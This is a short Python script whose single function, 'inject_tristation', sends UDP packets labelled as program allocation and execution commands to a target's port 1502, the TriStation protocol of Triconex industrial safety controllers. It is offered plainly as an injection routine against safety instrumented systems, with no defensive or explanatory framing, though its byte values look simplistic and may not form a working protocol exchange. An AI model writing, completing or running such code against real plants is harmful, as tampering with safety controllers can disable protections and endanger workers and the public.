import socket


def inject_tristation(target_ip):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    # Triconex TriStation protocol on UDP 1502
    AllocateProgram = b"\x05\x00\x00\x00"
    ExecuteProgram = b"\x06\x00\x00\x00"
    sock.sendto(AllocateProgram, (target_ip, 1502))
    sock.sendto(ExecuteProgram, (target_ip, 1502))
    sock.close()
